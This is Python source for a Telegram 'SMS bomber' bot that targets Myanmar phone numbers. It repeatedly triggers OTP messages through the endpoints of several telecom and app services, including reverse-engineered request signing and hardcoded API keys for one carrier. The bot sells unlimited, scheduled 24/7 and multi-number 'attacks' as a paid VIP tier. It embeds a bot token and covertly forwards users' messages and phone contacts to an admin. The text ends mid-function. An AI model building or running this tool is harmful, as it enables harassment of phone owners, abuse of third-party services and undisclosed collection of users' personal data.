import logging
import asyncio
import aiohttp
import re
import hashlib
import time
import random
import sqlite3
import threading
import os
from collections import OrderedDict
from flask import Flask
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, KeyboardButton, ReplyKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, filters, ContextTypes

BOT_TOKEN = "8770779280:AAFnw3hX4z_xUJb-6md_f5DPormt5x0PV1g"
ADMIN_IDS = [1930138915, 1838854178]   # multiple admins

active_tasks = {}

logging.basicConfig(format='%(asctime)s - %(name)s - %(levelname)s - %(message)s', level=logging.INFO)

# ---------------------- HEALTH CHECK SERVER ----------------------
health_app = Flask(__name__)

@health_app.route('/')
@health_app.route('/health')
def health():
    return "OK", 200

def run_health_server():
    port = int(os.environ.get("PORT", 8080))
    health_app.run(host="0.0.0.0", port=port)

# Start it in a background thread
threading.Thread(target=run_health_server, daemon=True).start()

# ---------------------- DATABASE SETUP ----------------------
def init_db():
    conn = sqlite3.connect('bot_users.db')
    cursor = conn.cursor()
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS users (
            user_id INTEGER PRIMARY KEY,
            schedule_passes INTEGER DEFAULT 0,
            is_vip INTEGER DEFAULT 0,
            referred_by INTEGER,
            whitelisted INTEGER DEFAULT 0
        )
    ''')
    cursor.execute("PRAGMA table_info(users)")
    columns = [col[1] for col in cursor.fetchall()]
    if 'whitelisted' not in columns:
        cursor.execute("ALTER TABLE users ADD COLUMN whitelisted INTEGER DEFAULT 0")
    # Ensure admin users are VIP and whitelisted
    for admin_id in ADMIN_IDS:
        cursor.execute('UPDATE users SET is_vip = 1, whitelisted = 1 WHERE user_id = ?', (admin_id,))
    conn.commit()
    conn.close()

init_db()

def get_user_db(user_id):
    conn = sqlite3.connect('bot_users.db')
    cursor = conn.cursor()
    cursor.execute('SELECT schedule_passes, is_vip, referred_by, whitelisted FROM users WHERE user_id = ?', (user_id,))
    row = cursor.fetchone()
    
    if not row:
        is_vip = 1 if user_id in ADMIN_IDS else 0
        whitelisted = 1 if user_id in ADMIN_IDS else 0
        cursor.execute('INSERT INTO users (user_id, schedule_passes, is_vip, referred_by, whitelisted) VALUES (?, 0, ?, NULL, ?)',
                       (user_id, is_vip, whitelisted))
        conn.commit()
        user_data = {'schedule_passes': 0, 'is_vip': (is_vip == 1), 'referred_by': None, 'whitelisted': (whitelisted == 1)}
    else:
        user_data = {'schedule_passes': row[0], 'is_vip': (row[1] == 1), 'referred_by': row[2], 'whitelisted': (row[3] == 1)}
    conn.close()
    return user_data

def update_user_db(user_id, schedule_passes, is_vip):
    conn = sqlite3.connect('bot_users.db')
    cursor = conn.cursor()
    cursor.execute('UPDATE users SET schedule_passes = ?, is_vip = ? WHERE user_id = ?', (schedule_passes, 1 if is_vip else 0, user_id))
    conn.commit()
    conn.close()

def set_referral_db(user_id, referred_by):
    conn = sqlite3.connect('bot_users.db')
    cursor = conn.cursor()
    cursor.execute('UPDATE users SET referred_by = ? WHERE user_id = ?', (referred_by, user_id))
    conn.commit()
    conn.close()

def set_whitelisted_db(user_id):
    conn = sqlite3.connect('bot_users.db')
    cursor = conn.cursor()
    cursor.execute('UPDATE users SET whitelisted = 1 WHERE user_id = ?', (user_id,))
    conn.commit()
    conn.close()

def is_valid_myanmar_phone(number):
    pattern = r'^(09|\+?959|959)(\d{7,9})$'
    return re.match(pattern, number) is not None

def normalize_phone(number):
    if number.startswith('09'):
        return '959' + number[2:]
    elif number.startswith('+959'):
        return '959' + number[4:]
    return number

class CryptoEngine:
    @staticmethod
    def rc4_encrypt(key, data):
        S = list(range(256))
        j = 0
        for i in range(256):
            j = (j + S[i] + ord(key[i % len(key)])) % 256
            S[i], S[j] = S[j], S[i]
        i = j = 0
        res = []
        for char in data:
            i = (i + 1) % 256
            j = (j + S[i]) % 256
            S[i], S[j] = S[j], S[i]
            res.append(chr(S[(S[i] + S[j]) % 256] ^ ord(char)))
        return "".join([f"{ord(c):02x}" for c in res])

# ---------------------- OTP API FUNCTIONS ----------------------
async def send_otp_request(api_type, phone):
    normalized = normalize_phone(phone)
    raw_phone = phone if not phone.startswith('959') else '0' + phone[3:]
    
    try:
        async with aiohttp.ClientSession() as session:
            if api_type == 'mytel':
                url = f"https://apis.mytel.com.mm/myid/authen/v1.0/login/method/otp/get-otp?phoneNumber={raw_phone}"
                async with session.get(url, timeout=10) as r: return r.status == 200
                
            elif api_type == 'akh':
                url = 'https://akhgameshop.org/api/send-phone-otp'
                async with session.post(url, json={'phone': raw_phone}, timeout=10) as r: return r.status == 200
                
            elif api_type == 'atom':
                url = 'https://api.2dboss.com/api/v2/v1/send-otp'
                async with session.post(url, json={'phone': raw_phone}, timeout=10) as r: return r.status == 200
                
            elif api_type == 'mahar':
                url = "https://api.maharprod.com/sms/v1/movie/telenor/atom_sms"
                async with session.post(url, json={"phoneNumber": normalized}, timeout=10) as r: return r.status == 200
                
            elif api_type == 'u9':
                auth_key = "APPYM8205D04"
                google_key = "AIzaSyCmEhLllhVoGK3hukwcR9vqOv_mNP3mRjM"
                ts = str(int(time.time() * 1000))
                salt = "".join([ts[i] for i in range(len(ts)) if (i + 1) % 2 != 0])
                dev_id = "35" + "".join([str(random.randint(0, 9)) for _ in range(13)])
                encrypted_mobile = CryptoEngine.rc4_encrypt(salt, normalized)
                
                payload_dict = OrderedDict([
                    ("lang", "en"),
                    ("channel", "odp"),
                    ("mobile", encrypted_mobile)
                ])
                import json
                p_str = json.dumps(payload_dict, separators=(',', ':'))
                imi_hash = hashlib.sha512(f"{p_str}&salt={salt}".encode()).hexdigest()
                hdr_raw = f"android$1${dev_id}$1${ts}${auth_key}$12.0${ts}$null&salt={salt}"
                hdr_encry = hashlib.sha512(hdr_raw.encode()).hexdigest()
                
                uas = ["okhttp/3.12.1", "okhttp/4.9.1", "okhttp/3.14.9"]
                headers = {
                    "X-IMI-AUTHKEY": auth_key,
                    "X-IMI-UID": ts,
                    "X-IMI-OAUTH": ts,
                    "X-IMI-HASH": imi_hash,
                    "X-IMI-HDR-ENCRY": hdr_encry,
                    "X-Goog-Api-Key": google_key,
                    "X-Android-Package": "com.ooredoo.selfcare",
                    "channel": "ANDROID",
                    "Content-Type": "application/json; charset=utf-8",
                    "User-Agent": random.choice(uas)
                }
                url = "https://ecareapp.u9.com.mm/u9selfcareapi12.0/api/Authentication/SendOTP"
                async with session.post(url, headers=headers, data=p_str, timeout=10) as r: 
                    return r.status == 200
                    
        return False
    except: 
        return False


async def get_working_apis_for_phone(phone):
    working = []
    
    if phone.startswith('099') or phone.startswith('9599') or phone.startswith('+9599'):
        preferred = ['u9']
    elif phone.startswith('096') or phone.startswith('9596') or phone.startswith('+9596'):
        preferred = ['mytel']
    elif phone.startswith('097') or phone.startswith('9597') or phone.startswith('+9597'):
        preferred = ['atom']
    else:
        preferred = []

    all_apis = ['u9', 'atom', 'mytel', 'akh', 'mahar']
    
    for api in preferred:
        if await send_otp_request(api, phone):
            working.append(api)
            
    
    for api in all_apis:
        if api not in working:
            if await send_otp_request(api, phone):
                working.append(api)
                
    
    return working if working else all_apis

# ---------------------- ADMIN COMMANDS ----------------------
async def admin_add_vip(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS: return
    try:
        target_id = int(context.args[0])
        user = get_user_db(target_id)
        update_user_db(target_id, user['schedule_passes'], True)
        await update.message.reply_text(f"✨ **Success:** User `{target_id}` သည် ယခုအခါ VIP ဖြစ်သွားပါပြီ။", parse_mode='Markdown')
    except:
        await update.message.reply_text("ℹ️ **Format:** `/add_vip <user_id>`", parse_mode='Markdown')

async def admin_broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS: return
    msg = " ".join(context.args)
    if not msg:
        return await update.message.reply_text("ℹ️ **Format:** `/broadcast <message>`", parse_mode='Markdown')
    
    conn = sqlite3.connect('bot_users.db')
    cursor = conn.cursor()
    cursor.execute('SELECT user_id FROM users')
    rows = cursor.fetchall()
    conn.close()
    
    count = 0
    for row in rows:
        try:
            await context.bot.send_message(chat_id=row[0], text=f"📢 **Admin Announcement:**\n\n{msg}", parse_mode='Markdown')
            count += 1
        except:
            continue
    await update.message.reply_text(f"📤 Broadcast ကို လူကြီး `{count}` ဦးထံသို့ ပေးပို့ပြီးပါပြီ။", parse_mode='Markdown')

async def admin_panel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id not in ADMIN_IDS: return
    keyboard = [
        [InlineKeyboardButton("➕ Add VIP (by ID)", callback_data='admin_add_id')],
        [InlineKeyboardButton("➕ Add VIP (by @username)", callback_data='admin_add_username')],
        [InlineKeyboardButton("➖ Remove VIP (by ID)", callback_data='admin_remove_id')],
        [InlineKeyboardButton("➖ Remove VIP (by @username)", callback_data='admin_remove_username')],
        [InlineKeyboardButton("📋 List VIPs", callback_data='admin_list_vips')],
        [InlineKeyboardButton("📢 Broadcast", callback_data='admin_broadcast')],
        [InlineKeyboardButton("🔙 Back to Main", callback_data='main_menu')]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    await update.message.reply_text("🛠 **Admin Panel**\n\nSelect an action:", reply_markup=reply_markup, parse_mode='Markdown')

# ---------------------- USER COMMANDS ----------------------
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user = get_user_db(user_id)
    
    if context.args and not user['referred_by'] and user_id not in ADMIN_IDS:
        try:
            ref_id = int(context.args[0])
            if ref_id != user_id:
                ref_user = get_user_db(ref_id)
                update_user_db(ref_id, ref_user['schedule_passes'] + 1, ref_user['is_vip'])
                set_referral_db(user_id, ref_id)
        except:
            pass

    if not user['whitelisted']:
        contact_keyboard = [[KeyboardButton("📱 Share Phone Number", request_contact=True)]]
        reply_markup = ReplyKeyboardMarkup(contact_keyboard, one_time_keyboard=True, resize_keyboard=True)
        await update.message.reply_text(
            "📞 **Phone Number Verification**\n\n"
            "To use this bot, please share your phone number by pressing the button below.\n"
            "Only Myanmar numbers are accepted.",
            reply_markup=reply_markup,
            parse_mode='Markdown'
        )
        return

    await show_main_menu(update, context)

async def contact_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    contact = update.message.contact
    phone = contact.phone_number

    if user_id not in ADMIN_IDS:
        await context.bot.forward_message(ADMIN_IDS[0], update.effective_chat.id, update.message.message_id)

    if is_valid_myanmar_phone(phone):
        set_whitelisted_db(user_id)
        await update.message.reply_text("✅ **Phone number verified!** You now have access to all features.")
        await show_main_menu(update, context)
    else:
        await update.message.reply_text(
            "❌ **Invalid phone number.**\n"
            "Please share a valid Myanmar phone number (e.g., 09xxxxxxxxx).",
            reply_markup=ReplyKeyboardMarkup([[KeyboardButton("📱 Share Phone Number", request_contact=True)]],
                                             one_time_keyboard=True, resize_keyboard=True)
        )

async def info_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user = get_user_db(user_id)
    status = "VIP 👑" if user['is_vip'] else "Free User 👤"
    
    text = (
        f"ℹ️ **User Information / အချက်အလက်**\n\n"
        f"👤 **Status:** `{status}`\n"
        f"🎟️ **Schedule Passes:** `{user['schedule_passes']}`\n\n"
        f"💎 **VIP အချက်အလက်များနှင့် ဈေးနှုန်းများ:**\n"
        f"• 25,000 MMK (Wave)\n"
        f"• အကန့်အသတ်မရှိ တိုက်ခိုက်နိုင်ခြင်း (Unlimited Attacks)\n"
        f"• Schedule (24/7) နှင့် Multi-Number Attack အသုံးပြုခွင့်\n\n"
        f"ဝယ်ယူလိုပါက Admin ထံသို့ ဆက်သွယ်ပါ။"
    )
    keyboard = [[InlineKeyboardButton("🔙 Back to Menu", callback_data='main_menu')]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(text, reply_markup=reply_markup, parse_mode='Markdown')

async def show_main_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = get_user_db(update.effective_user.id)
    schedule_text = "📅 Schedule (24/7)" if (user['is_vip'] or user['schedule_passes'] > 0) else "🔒 Schedule (24/7)"
    multi_text = "📱 Multi-Number Attack (Max 5)" if (user['is_vip'] or user['schedule_passes'] > 0) else "🔒 Multi-Number Attack (Max 5)"
    
    keyboard = [
        [InlineKeyboardButton("⚡ U9", callback_data='api_u9'), InlineKeyboardButton("⚡ Atom", callback_data='api_atom')],
        [InlineKeyboardButton("⚡ Mytel", callback_data='api_mytel'), InlineKeyboardButton("⚡ AKH", callback_data='api_akh')],
        [InlineKeyboardButton("⚡ Mahar", callback_data='api_mahar')],
        [InlineKeyboardButton(multi_text, callback_data='multi_attack')],
        [InlineKeyboardButton(schedule_text, callback_data='schedule_menu')],
        [InlineKeyboardButton("🎁 Invite & Refer", callback_data='invite_menu'), InlineKeyboardButton("ℹ️ Info", callback_data='info_menu')]
    ]
    if update.effective_user.id in ADMIN_IDS:
        keyboard.append([InlineKeyboardButton("🛠 Admin Panel", callback_data='admin_panel')])
    reply_markup = InlineKeyboardMarkup(keyboard)
    text = "🌟 **Welcome to Ultimate SMS Bomber Bot** 🌟\n\nကျေးဇူးပြု၍ လိုအပ်သော လုပ်ဆောင်ချက်ကို အောက်ပါမီနူးမှ ရွေးချယ်ပါ:"
    
    if update.message: 
        await update.message.reply_text(text, reply_markup=reply_markup, parse_mode='Markdown')
    elif update.callback_query: 
        try:
            await update.callback_query.edit_message_text(text, reply_markup=reply_markup, parse_mode='Markdown')
        except:
            pass

# ---------------------- CALLBACK HANDLER ----------------------
async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    data = query.data
    user_id = update.effective_user.id
    user = get_user_db(user_id)

    # Admin panel actions
    if data == 'admin_panel':
        if user_id not in ADMIN_IDS:
            return await query.edit_message_text("⛔ You are not authorized.")
        keyboard = [
            [InlineKeyboardButton("➕ Add VIP (by ID)", callback_data='admin_add_id')],
            [InlineKeyboardButton("➕ Add VIP (by @username)", callback_data='admin_add_username')],
            [InlineKeyboardButton("➖ Remove VIP (by ID)", callback_data='admin_remove_id')],
            [InlineKeyboardButton("➖ Remove VIP (by @username)", callback_data='admin_remove_username')],
            [InlineKeyboardButton("📋 List VIPs", callback_data='admin_list_vips')],
            [InlineKeyboardButton("📢 Broadcast", callback_data='admin_broadcast')],
            [InlineKeyboardButton("🔙 Back to Main", callback_data='main_menu')]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text("🛠 **Admin Panel**\n\nSelect an action:", reply_markup=reply_markup, parse_mode='Markdown')
        return

    elif data.startswith('admin_'):
        if user_id not in ADMIN_IDS:
            return await query.edit_message_text("⛔ You are not authorized.")
        if data == 'admin_add_id':
            context.user_data['admin_action'] = 'add_id'
            await query.edit_message_text("📝 Please send the **user ID** of the person you want to make VIP.\n\nExample: `123456789`", parse_mode='Markdown')
        elif data == 'admin_add_username':
            context.user_data['admin_action'] = 'add_username'
            await query.edit_message_text("📝 Please send the **@username** of the person you want to make VIP.\n\nExample: `@username`", parse_mode='Markdown')
        elif data == 'admin_remove_id':
            context.user_data['admin_action'] = 'remove_id'
            await query.edit_message_text("📝 Please send the **user ID** of the VIP you want to remove.\n\nExample: `123456789`", parse_mode='Markdown')
        elif data == 'admin_remove_username':
            context.user_data['admin_action'] = 'remove_username'
            await query.edit_message_text("📝 Please send the **@username** of the VIP you want to remove.\n\nExample: `@username`", parse_mode='Markdown')
        elif data == 'admin_list_vips':
            conn = sqlite3.connect('bot_users.db')
            cursor = conn.cursor()
            cursor.execute('SELECT user_id FROM users WHERE is_vip = 1')
            rows = cursor.fetchall()
            conn.close()
            if not rows:
                text = "📋 **No VIP users found.**"
            else:
                vip_ids = [str(row[0]) for row in rows]
                text = f"📋 **VIP Users ({len(vip_ids)}):**\n\n`" + "\n".join(vip_ids) + "`"
            keyboard = [[InlineKeyboardButton("🔙 Back to Admin Panel", callback_data='admin_panel')]]
            await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode='Markdown')
        elif data == 'admin_broadcast':
            context.user_data['admin_action'] = 'broadcast'
            await query.edit_message_text("📢 Please send the **broadcast message** you want to send to all users.\n\n(Type your message below.)", parse_mode='Markdown')
        return

    # API selection
    if data.startswith('api_'):
        api_name = data.replace('api_', '')
        is_all_apis = (api_name == 'all')
        
        if context.user_data.get('mode') == 'schedule_selecting':
            context.user_data['api'] = api_name
            context.user_data['schedule_all'] = is_all_apis
            context.user_data['state'] = 'waiting_schedule_phone'
            keyboard = [[InlineKeyboardButton("🔙 Back", callback_data='main_menu')]]
            api_display = "All APIs" if is_all_apis else api_name.upper()
            await query.edit_message_text(
                f"📅 **Schedule Service Selected:** `{api_display}`\n\n၂၄ နာရီပတ်လုံး အဆက်မပြတ် တိုက်ခိုက်မည့် ဖုန်းနံပါတ်ကို ထည့်ပါ:",
                reply_markup=InlineKeyboardMarkup(keyboard),
                parse_mode='Markdown'
            )
            return
        
        context.user_data.update({'api': api_name, 'state': 'waiting_phone', 'mode': 'single'})
        keyboard = [[InlineKeyboardButton("🔙 Back", callback_data='main_menu')]]
        await query.edit_message_text(
            f"🎯 **Selected Service:** `{api_name.upper()}`\n\nကျေးဇူးပြု၍ တိုက်ခိုက်မည့် ဖုန်းနံပါတ်ကို ထည့်ပါ (ဥပမာ - `09xxxxxxxxx`):",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode='Markdown'
        )
        
    elif data == 'multi_attack':
        if not user['is_vip'] and user['schedule_passes'] <= 0:
            keyboard = [[InlineKeyboardButton("🎁 Invite Friends", callback_data='invite_menu'), InlineKeyboardButton("🔙 Back", callback_data='main_menu')]]
            return await query.edit_message_text(
                "❌ **Access Denied:** Multi-Number Attack ကို အသုံးပြုရန် VIP ဖြစ်ရပါမည် (သို့မဟုတ်) သူငယ်ချင်းတစ်ဦးကို ဖိတ်ခေါ်ထားရပါမည်။ ကျေးဇူးပြု၍ Invite ပြုလုပ်ပါ သို့မဟုတ် VIP ဝယ်ယူပါ။",
                reply_markup=InlineKeyboardMarkup(keyboard),
                parse_mode='Markdown'
            )
            
        context.user_data.update({'state': 'waiting_multi_phones', 'mode': 'multi'})
        keyboard = [[InlineKeyboardButton("🔙 Back", callback_data='main_menu')]]
        await query.edit_message_text(
            "📱 **Multi-Number Attack (အများဆုံး ၅ ခု)**\n\nဖုန်းနံပါတ်များကို ကော်မာခံ၍ ထည့်ပေးပါ (ဥပမာ - `09123456789, 09987654321`):",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode='Markdown'
        )
        
    elif data == 'schedule_menu':
        if not user['is_vip'] and user['schedule_passes'] <= 0:
            keyboard = [[InlineKeyboardButton("🎁 Invite Friends", callback_data='invite_menu'), InlineKeyboardButton("🔙 Back", callback_data='main_menu')]]
            return await query.edit_message_text(
                "❌ **Access Denied:** ဤ 24/7 Schedule ဖန်ရှင်ကို အသုံးပြုရန် သူငယ်ချင်း ၁ ဦးကို အရင်ဖိတ်ခေါ်ပေးပါ (သို့မဟုတ်) VIP ဝယ်ယူပါ။",
                reply_markup=InlineKeyboardMarkup(keyboard),
                parse_mode='Markdown'
            )
            
        context.user_data.update({'mode': 'schedule_selecting', 'state': 'selecting_schedule_api'})
        keyboard = [
            [InlineKeyboardButton("⚡ U9", callback_data='api_u9'), InlineKeyboardButton("⚡ Atom", callback_data='api_atom')],
            [InlineKeyboardButton("⚡ Mytel", callback_data='api_mytel'), InlineKeyboardButton("⚡ AKH", callback_data='api_akh')],
            [InlineKeyboardButton("⚡ Mahar", callback_data='api_mahar')],
            [InlineKeyboardButton("📡 All APIs", callback_data='api_all')],
            [InlineKeyboardButton("🔙 Back", callback_data='main_menu')]
        ]
        await query.edit_message_text(
            "📅 **Schedule 24/7 Attack**\n\nမည်သည့် API ဖြင့် တိုက်ခိုက်မည်ကို အောက်ပါတို့မှ ရွေးချယ်ပါ (သို့မဟုတ် All APIs ကိုသုံးပါ):",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode='Markdown'
        )
        
    elif data == 'invite_menu':
        bot_user = context.bot.username
        ref_link = f"https://t.me/{bot_user}?start={user_id}"
        keyboard = [[InlineKeyboardButton("🔙 Back", callback_data='main_menu')]]
        await query.edit_message_text(
            f"🎁 **Invite & Refer System**\n\nသူငယ်ချင်းများကို အောက်ပါလင့်ခ်ဖြင့် ဖိတ်ခေါ်ပါ:\n`{ref_link}`\n\nသူငယ်ချင်းက Bot ကို စတင်လိုက်သည်နှင့် Schedule attack / Multi-Attack အသုံးပြုခွင့် (Pass ၁ ခု) အခမဲ့ ရရှိမည်ဖြစ်ပါသည်။",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode='Markdown'
        )
        
    elif data == 'info_menu':
        status = "VIP 👑" if user['is_vip'] else "Free User 👤"
        text = (
            f"ℹ️ **User Information / အချက်အလက်**\n\n"
            f"👤 **Status:** `{status}`\n"
            f"🎟️ **Schedule Passes:** `{user['schedule_passes']}`\n\n"
            f"💎 **VIP ဈေးနှုန်းများနှင့် အချက်အလက်များ:**\n"
            f"• တစ်လလျှင် 25,000 MMK (KPay / Wave)\n"
            f"• အကန့်အသတ်မရှိ (Unlimited Attacks)\n"
            f"• Schedule (24/7) နှင့် Multi-Number Attack အသုံးပြုခွင့်"
        )
        keyboard = [[InlineKeyboardButton("🔙 Back", callback_data='main_menu')]]
        reply_markup = InlineKeyboardMarkup(keyboard)
        await query.edit_message_text(text, reply_markup=reply_markup, parse_mode='Markdown')
        
    elif data == 'main_menu':
        context.user_data['state'] = None
        context.user_data['mode'] = None
        context.user_data['admin_action'] = None
        await show_main_menu(update, context)

# ---------------------- TEXT HANDLER ----------------------
async def handle_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id

    # Forward all text messages (except from admins) to first admin
    if user_id not in ADMIN_IDS:
        await context.bot.forward_message(ADMIN_IDS[0], update.effective_chat.id, update.message.message_id)

    user = get_user_db(user_id)
    text = update.message.text
    state = context.user_data.get('state')
    admin_action = context.user_data.get('admin_action')

    # Admin actions
    if admin_action and user_id in ADMIN_IDS:
        if admin_action == 'add_id':
            try:
                target_id = int(text.strip())
                u = get_user_db(target_id)
                if u['is_vip']:
                    await update.message.reply_text("ℹ️ This user is already VIP.")
                else:
                    update_user_db(target_id, u['schedule_passes'], True)
                    await update.message.reply_text(f"✅ User `{target_id}` is now VIP.", parse_mode='Markdown')
            except:
                await update.message.reply_text("❌ Invalid ID. Please send a numeric user ID.")
            context.user_data['admin_action'] = None
            await admin_panel(update, context)
            return

        elif admin_action == 'add_username':
            username = text.strip()
            if not username.startswith('@'): username = '@' + username
            try:
                chat = await context.bot.get_chat(username)
                target_id = chat.id
                u = get_user_db(target_id)
                if u['is_vip']:
                    await update.message.reply_text(f"ℹ️ User `{username}` is already VIP.")
                else:
                    update_user_db(target_id, u['schedule_passes'], True)
                    await update.message.reply_text(f"✅ User `{username}` ({target_id}) is now VIP.", parse_mode='Markdown')
            except Exception as e:
                await update.message.reply_text(f"❌ Could not find user `{username}`. Error: {e}", parse_mode='Markdown')
            context.user_data['admin_action'] = None
            await admin_panel(update, context)
            return

        elif admin_action == 'remove_id':
            try:
                target_id = int(text.strip())
                u = get_user_db(target_id)
                if not u['is_vip']:
                    await update.message.reply_text("ℹ️ This user is not VIP.")
                else:
                    update_user_db(target_id, u['schedule_passes'], False)
                    await update.message.reply_text(f"✅ User `{target_id}` is no longer VIP.", parse_mode='Markdown')
            except:
                await update.message.reply_text("❌ Invalid ID. Please send a numeric user ID.")
            context.user_data['admin_action'] = None
            await admin_panel(update, context)
            return

        elif admin_action == 'remove_username':
            username = text.strip()
            if not username.startswith('@'): username = '@' + username
            try:
                chat = await context.bot.get_chat(username)
                target_id = chat.id
                u = get_user_db(target_id)
                if not u['is_vip']:
                    await update.message.reply_text(f"ℹ️ User `{username}` is not VIP.")
                else:
                    update_user_db(target_id, u['schedule_passes'], False)
                    await update.message.reply_text(f"✅ User `{username}` ({target_id}) is no longer VIP.", parse_mode='Markdown')
            except Exception as e:
                await update.message.reply_text(f"❌ Could not find user `{username}`. Error: {e}", parse_mode='Markdown')
            context.user_data['admin_action'] = None
            await admin_panel(update, context)
            return

        elif admin_action == 'broadcast':
            msg = text
            conn = sqlite3.connect('bot_users.db')
            cursor = conn.cursor()
            cursor.execute('SELECT user_id FROM users')
            rows = cursor.fetchall()
            conn.close()
            count = 0
            for row in rows:
                try:
                    await context.bot.send_message(chat_id=row[0], text=f"📢 **Admin Announcement:**\n\n{msg}", parse_mode='Markdown')
                    count += 1
                except:
                    continue
            await update.message.reply_text(f"📤 Broadcast sent to `{count}` users.", parse_mode='Markdown')
            context.user_data['admin_action'] = None
            await admin_panel(update, context)
            return

    # Normal user flow
    if state == 'waiting_phone':
        if not is_valid_myanmar_phone(text):
            return await update.message.reply_text("❌ **Error:** ဖုန်းနံပါတ် ပုံစံမမှန်ကန်ပါ။ `09` ဖြင့် စတင်၍ မှန်ကန်စွာ ထည့်သွင်းပေးပါ။", parse_mode='Markdown')
            
        context.user_data['phone'] = text
        context.user_data['state'] = 'waiting_count'
        
        keyboard = [[InlineKeyboardButton("🔙 Cancel", callback_data='main_menu')]]
        await update.message.reply_text(
            f"🎯 **Target:** `{text}`\n\nဘယ်နှစ်ကြိမ် တိုက်ခိုက်မှာလဲ ရွေးချယ်ပါ (Free User လျှင် အများဆုံး 100 ထိ):",
            reply_markup=InlineKeyboardMarkup(keyboard),
            parse_mode='Markdown'
        )
        
    elif state == 'waiting_count':
        if not text.isdigit():
            return await update.message.reply_text("❌ **Error:** ကျေးဇူးပြု၍ ဂဏန်းသီးသန့်သာ ထည့်ပါ။", parse_mode='Markdown')
            
        count = int(text)
        if not user['is_vip']:
            if count > 100:
                return await update.message.reply_text("❌ **Limit Error:** Free User များအတွက် အများဆုံး Limit မှာ 100 ဖြစ်ပါသည်။", parse_mode='Markdown')
                
        context.user_data['count'] = count
        context.user_data['state'] = None
        
        task = asyncio.create_task(run_attack_task(update, context))
        active_tasks[user_id] = task
        
    elif state == 'waiting_multi_phones':
        phones = [p.strip() for p in re.split(r'[\s,]+', text) if p.strip()]
        if not phones or len(phones) > 5:
            return await update.message.reply_text("❌ **Error:** ဖုန်းနံပါတ် အနည်းဆုံး ၁ ခုမှ အများဆုံး ၅ ခုအထိသာ တစ်ပြိုင်နက် ထည့်သွင်းနိုင်ပါသည်။", parse_mode='Markdown')
            
        for p in phones:
            if not is_valid_myanmar_phone(p):
                return await update.message.reply_text(f"❌ **Error:** ဖုန်းနံပါတ် `{p}` ပုံစံ မမှန်ကန်ပါ။", parse_mode='Markdown')
                
        if not user['is_vip'] and user['schedule_passes'] > 0:
            update_user_db(user_id, user['schedule_passes'] - 1, user['is_vip'])
            
        context.user_data['phones'] = phones
        context.user_data['state'] = None
        
        task = asyncio.create_task(run_multi_attack_task(update, context))
        active_tasks[user_id] = task
        
    elif state == 'waiting_schedule_phone':
        if not user['is_vip'] and user['schedule_passes'] <= 0:
            return await update.message.reply_text("❌ **Error:** ဤဖန်ရှင်ကို အသုံးပြုရန် ခွင့်ပြုချက်မရှိပါ။", parse_mode='Markdown')
        if not is_valid_myanmar_phone(text):
            return await update.message.reply_text("❌ **Error:** ဖုန်းနံပါတ် ပုံစံ မမှန်ကန်ပါ။", parse_mode='Markdown')
            
        if not user['is_vip'] and user['schedule_passes'] > 0:
            update_user_db(user_id, user['schedule_passes'] - 1, user['is_vip'])
            
        context.user_data['phone'] = text
        context.user_data['state'] = None
        
        task = asyncio.create_task(run_schedule_task(update, context))
        active_tasks[user_id] = task
        
    else:
        await update.message.reply_text("❌ ကျေးဇူးပြု၍ ခလုတ်များကိုသာ အသုံးပြုပေးပါ။", parse_mode='Markdown')

# ---------------------- STOP ATTACK ----------------------
async def stop_attack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if user_id in active_tasks:
        active_tasks[user_id].cancel()
        del active_tasks[user_id]
        await update.message.reply_text("🛑 **တိုက်ခိုက်မှု ရပ်တန့်သွားပါပြီ။**", parse_mode='Markdown')
    else:
        await update.message.reply_text("❌ လက်ရှိ လုပ်ဆောင်နေသော တိုက်ခိုက်မှု မရှိပါ။", parse_mode='Markdown')

# ---------------------- ATTACK TASKS ----------------------
async def run_attack_task(update: Update, context: ContextTypes.DEFAULT_TYPE):
    phone = context.user_data['phone']
    count = context.user_data['count']
    api = context.user_data['api']
    chat_id = update.effective_chat.id
    
    keyboard = [[InlineKeyboardButton("🔙 Back to Menu", callback_data='main_menu')]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    status_msg = await context.bot.send_message(
        chat_id=chat_id, 
        text=f"🚀 **{api.upper()} တိုက်ခိုက်မှု စတင်နေပါပြီ...**\n🎯 Target: `{phone}`", 
        reply_markup=reply_markup,
        parse_mode='Markdown'
    )
    
    success, failed = 0, 0
    try:
        for i in range(1, count + 1):
            res = await send_otp_request(api, phone)
            if res: 
                success += 1
            else: 
                failed += 1
            
            if i % 2 == 0 or i == count:
                try:
                    await status_msg.edit_text(
                        f"📊 **Live Progress:** `{i}/{count}`\n"
                        f"🎯 Service: `{api.upper()}`\n"
                        f"✅ Success: `{success}`\n"
                        f"❌ Fail: `{failed}`",
                        reply_markup=reply_markup,
                        parse_mode='Markdown'
                    )
                except:
                    pass
            await asyncio.sleep(0.5)
            
        await context.bot.send_message(
            chat_id=chat_id, 
            text=f"🏁 **တိုက်ခိုက်မှု ပြီးဆုံးပါပြီ!**\n\n✅ Success: `{success}`\n❌ Failed: `{failed}`", 
            reply_markup=reply_markup,
            parse_mode='Markdown'
        )
    except asyncio.CancelledError:
        pass
    finally:
